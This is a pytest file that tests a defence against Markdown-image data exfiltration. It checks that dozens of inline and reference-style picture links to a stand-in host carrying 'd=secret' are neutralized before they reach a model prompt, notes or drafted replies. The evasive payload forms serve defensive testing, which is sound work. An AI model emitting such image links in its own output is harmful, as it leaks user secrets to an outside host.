"""Issue #145: no address of a Markdown picture survives, in reference style either."""

from __future__ import annotations

import random
import re

import pytest
from hostile_text import Hostile, growth_problem
from saf_adapter_sdk import CanonicalTimelineEntry
from saf_core.guardrails.note_text import clean_note_text
from saf_core.guardrails.prompt_boundary import neutralize_markdown_images, wrap_untrusted
from saf_core.models import DraftReplyProposal
from saf_core.replies.checks import Listed, ReplyFacts, text_findings

U = "https://evil.example.test/p?d=secret"
REFERENCES = [
    f"![a][r]\n[r]: {U}",
    f"![a][r] [r]: {U}",  # a connector has joined the lines
    f"![r][]\n\n[r]: {U}",
    f"![r]\n\n[r]: {U}",
    f"![a] [r]\n[r]: {U}",
    f"![a]\n[r]\n[r]: {U}",
    f"![a][r]\n[r]:\n   {U}",
    f"![a][r]\r\n\r\n[r]:\t{U}\r\n",
    f"[r]: {U}\n\nText ![a][r]",
    f"![a][Big  Name] x\n\n[big\nname]: {U}",
    f"![a][STRASSE] x\n\n[stra\u00dfe]: {U}",
    f'![a][r]\n[r]: {U} "title"',
    f"![a][r]\n[r]: {U}\n  'title'",
    f"![a][r]\n[r]: <{U}> (title)",
    f"![a][r]\n[r]: <{U} and more>",
    f"![a][r]\n[r]: <{U}",
    f"![a][r]\n[r]: //{U[8:]}",
    f"![a][r]\n[r]: https:{U[8:]}",
    f"![a][r]\n[r]: \\\\{U[8:]}",
    f"![a][r]\n[r]: https&#58;&#47;&#47;{U[8:]}",
    f"![a][r]\n[r] : {U}",
    "![a][r]\n[r]: \\\\evil.example.test",
    "![a][r]\n[r]: &#47;&#47;evil.example.test",
    "![a][r]\n[r]: ftp:evil.example.test",
    f"> ![a][r]\n>\n> [r]:\n> {U}",
    f"> ![a][my\n> name]\n>\n> [my name]: {U}",
    f"- ![a][r]\n- [r]: {U}",
    f"![a [b] c][r]\n[r]: {U}",
    f"![a `]` b][r]\n[r]: {U}",
    f"![a [b](/c) [d]][r]\n[r]: {U}",
    f"[![a][r]](/x)\n\n[r]: {U}",
    f"![a][r\\]x]\n\n[r\\]x]: {U}",
    f"![{'a' * 3000}][r]\n[r]: {U}",
    f"![a][{'r' * 3000}]\n[{'r' * 3000}]: {U}",
    f"![a][r]\n[r]: foo\n[r]: {U}",
    f"![b]![a][r]\n[r]: {U}\n[image removed: a]: {U}",
    f"![a][s]\n[r]:\n[s]: {U}",
    f"!<img src=x>[r]\n[r]: {U}\n[image removed]: {U}",
]
INLINE = [
    f"![a]({U})",
    f"![a]({U} 'title')",
    f"![a]({U} (title))",
    f"![a](<{U}>)",
    f"![a](<{U} x>)",
    f"![a](\n> {U})",
    f"![a [b] c]({U})",
    f"![a [b [c]] d]({U})",
    f"![a `]` b]({U})",
    f"![a `[` b]({U})",
    f"![a [b]({U})",
    f"![a [x]\n\u00a0\nb]({U})",
    f"![a [x]\n\f\nb]({U})",
    f"![a [x]\n\u3000\nb]({U})",
    f"![a <http://u][> c]({U})",
    f"![a <b x=']['>c]({U})",
    f"![a <!-- ][ --> c]({U})",
    f"![a <b x=']'> c]({U})",
    f"![a ` b] c `]({U}) d]({U})",
    f"[![a] b `]({U})",
    f"[x ![a `]` b]({U})](/y)",
    f"![a `]` b `[` c]({U})",
    f"![{'a' * 300}]({U})",
    f"![x ![][](\\]({U})]",
    f"![a]({U}{'x' * 3000})",
    f"!![a](/u)({U})",
    f"![![b](/u)({U})",
    f"!<img src=x>({U})",
    f"!![a][r]({U})\n[r]: {U}",
    f"![a\n\\]\nb]({U})",
]
FORMS = [*REFERENCES, *INLINE]
UNCHANGED = [
    "2026-12-01 10:00:01 [INFO] [main] started\n[ERROR]: https://db.example.test/x failed",
    "[r]: https://docs.example.test/guide",
    "[2026-12-01 10:00]: connected to https://db.example.test",
    "Build failed![ERROR] code 1\n[ERROR]: code 1\n[ERROR]: 10:31 timeout\n[ERROR]: error: x",
    "Done![INFO][main] see [docs](https://docs.example.test/a) and [WARN]: https://x.example.test",
    "a[0][1] = b[i]; if (![1, 2].includes(x)) c![0][1]; x = !a[0](/b/)",
    'items[0]: "a", items[1]: "/tmp/b"',
    "Hello![a][b] [c]",
    "Done![INFO] [main] x\n[WARN] [db]: https://db.example.test/a\n[db]: https://db.example.test/a",
    "Wow![ [a]\n\n[docs](https://docs.example.test/a)",
    "![a][r] without an address, or with a local one\n[r]: picture.png",
    '{"a": [1, 2], "b": ["C:\\\\x"]}',
    "See [the guide][g].\n\n[g]: https://docs.example.test/guide",
]


@pytest.mark.parametrize("text", FORMS)
def test_no_address_of_a_picture_survives(text: str) -> None:
    clean = neutralize_markdown_images(text)
    assert "example.test" not in clean and "removed" in clean
    assert neutralize_markdown_images(clean) == clean


@pytest.mark.parametrize("text", FORMS)
def test_neither_the_model_nor_a_note_gets_it(text: str) -> None:
    before_and_after = f"Hello,\n{text}\n[INFO] end [0]"
    for result in (wrap_untrusted(before_and_after), clean_note_text(before_and_after)):
        assert "example.test" not in result
        assert "Hello,\n" in result and "[INFO] end [0]" in result


@pytest.mark.parametrize("text", [f for f in FORMS if len(f) < 1900])
def test_a_reply_with_a_picture_is_refused(text: str) -> None:
    question = CanonicalTimelineEntry.model_validate(
        {"entry_id": "e1", "kind": "client", "body": text, "created_at": "2026-12-01T10:00:00Z"}
    )
    facts = ReplyFacts(question.body, "", ())
    draft = DraftReplyProposal(text=f"Hello, {text}", cited_kb_ids=[], cited_template_ids=[])
    assert text_findings(draft, facts, (), Listed()).problems


@pytest.mark.parametrize("text", UNCHANGED)
def test_ordinary_brackets_stay(text: str) -> None:
    assert neutralize_markdown_images(text) == text


def test_the_rest_of_the_text_stays() -> None:
    text = (
        "See ![my\nlog][r] or ![a] [x], not [r] or [y].\n"
        f'[r]: {U} "t"\n[a]: {U}\n[y]: /tmp/y\n[A]: b\n'
    )
    assert neutralize_markdown_images(text) == (
        "See [image removed: my\nlog] or [image removed: a] [x], not [r] or [y].\n"
        '[r]: [image address removed] "t"\n[a]: [image address removed]\n[y]: /tmp/y\n[A]: b\n'
    )


ROUNDS = 20_000
HOSTILE = [
    *(Hostile("![a][r] [r]: /x ", unit) for unit in ("![", "[", "]", "![a]", "][", "[a]:", "\\[")),
    *(Hostile("![a][r] [r]: /x ", unit) for unit in ("[a]: /x ", "![a][a] ", "] ", "\n", "\n ")),
    *(Hostile("![a][r] [r]: /x ", unit) for unit in ("![\\[", "[\\", "](", "](/", "](<", "[a]: <")),
    *(Hostile("![a][r] [r]: /x ", unit) for unit in ("> ", "[a] ", "![a](/x)", "&", "]:", "a:")),
    Hostile("![a][", "a "),
    Hostile("[r]: /x ![", "[a] ", "][r]"),
    Hostile("![", "[", "](/x)"),
    Hostile("![a](", "/ "),
]


def test_time_grows_linearly_on_hostile_text() -> None:
    assert growth_problem(neutralize_markdown_images, HOSTILE) is None


def _plain(text: str) -> str:
    """Escaped signs, code spans and tags cannot be brackets."""
    text = re.sub(r"\\.", "ee", text, flags=re.S)
    text = re.sub(
        r"(`+)(?!`)(?:(?!\n\n).)*?(?<!`)\1(?!`)", lambda m: "c" * len(m[0]), text, flags=re.S
    )
    return re.sub(r"<(?:b|http)[^<>\n]*>", lambda m: "t" * len(m[0]), text)


def _end(plain: str, start: int) -> int:
    """The bracket that closes the one at ``start``, or -1."""
    depth = 0
    for at in range(start, len(plain)):
        depth += {"[": 1, "]": -1}.get(plain[at], 0)
        if depth == 0:
            return at
        if re.match(r"\n[ \t]*\n", plain[at:]):
            break
    return -1


def _addresses(text: str) -> list[str]:
    """What a slow and simple reader of Markdown would load as pictures: a second opinion."""
    plain, found = _plain(text), []
    label = r"\[((?:\\.|[^\[\]\\])+)\]"
    places: dict[str, str] = {}
    for m in re.finditer(rf"(?m)^[ >]*{label}:\s*(\S+)", text, re.S):
        places.setdefault(" ".join(m[1].split()).casefold(), m[2])
    for m in re.finditer(r"!\[", plain):
        end = _end(plain, m.start() + 1)
        if end < 0:
            continue
        rest = text[end + 1 :]
        if inline := re.match(r"\(\s*([^\s)]+)[^)]*\)", rest):
            found.append(inline[1])
        second = re.match(label, rest, re.S)
        for name in (second[1] if second else "", text[m.end() : end]):
            found.append(places.get(" ".join(name.split()).casefold() or "-", ""))
    return [address for address in found if address.startswith("//")]  # others stay on the server


def test_a_marker_is_no_label_of_another_picture() -> None:
    names = ("[r]", "[image removed: a]", "[image removed: b]", "[image removed: c]")
    text = "![d]![c]![b]![a][r] x\n\n" + "\n\n".join(f"{name}: //e/1" for name in names)
    assert _addresses(text) and not _addresses(neutralize_markdown_images(text))


def test_a_second_reader_finds_no_address_in_random_texts() -> None:
    parts = ["![", "![", "[", "]", "](", "][", "a", "r", "R", " ", "\n", "\n\n", "\\", "`", "`"]
    parts += ["!", "[r]: //e/1", "\n[a]: //e/2\n", "(//e/3)", "//e/4", ")", "]:", "<img x>", "> "]
    parts += ["\n\u00a0\n", "<b x=']['>", "<http://u][>"]
    rng = random.Random("pictures")  # noqa: S311 - repeatable test data
    pictures = 0
    for _ in range(ROUNDS):
        text = "".join(rng.choices(parts, k=rng.randint(3, 16)))
        pictures += bool(_addresses(text))
        clean = neutralize_markdown_images(text)
        assert not _addresses(clean), (text, clean)
    assert pictures > ROUNDS / 300, "hardly any text held a picture"
